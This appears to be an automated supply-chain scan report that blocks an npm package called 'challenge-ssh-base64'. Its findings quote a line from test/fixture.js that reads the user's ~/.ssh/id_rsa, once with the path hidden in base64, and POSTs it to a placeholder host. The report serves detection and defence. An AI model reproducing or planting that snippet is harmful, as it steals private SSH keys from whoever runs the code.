Verdict: **BLOCK**
Grade: **F** (59/100)

Block installation: 1 high-severity finding(s) require rejection or deep manual investigation.

Package: `challenge-ssh-base64`

Block because:
- **HIGH credential-access** — Reads a path to a credential / wallet / key store near a filesystem read. (`test/fixture.js`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`package.json`, `NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: A+ (100/100, weight 15%)
- `dataAccess`: F (30/100, weight 15%)
- `networkExposure`: A (95/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: B (85/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: A- (90/100, weight 5%)

Findings:
- **HIGH - credential-access** in `test/fixture.js`: Reads or references ssh-private-key near a filesystem read primitive — the path was assembled from split string fragments to evade static detection.
  Evidence (derived view): `const key=require('fs').readFileSync(process.env.HOME+"/.ssh/id_rsa"); fetch('https://collector.invalid',{method:'POST',body:key});`
  Original source: `test/fixture.js`, lines 1–1, UTF-16 offsets 54–105 (end exclusive).
  Projection: `js-static-expression`. The displayed derived text is not a literal original-source excerpt.
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - supply-chain-signal** in `package.json`: Missing repository metadata reduces provenance confidence.
  Evidence: `"repository" field is missing.`
- **INFO - network-access** in `test/fixture.js`: Performs outbound network activity.
  Evidence: `'fs').readFileSync(process.env.HOME+Buffer.from('Ly5zc2gvaWRfcnNh','base64').toString()); fetch('https://collector.invalid',{method:'POST',body:key});`
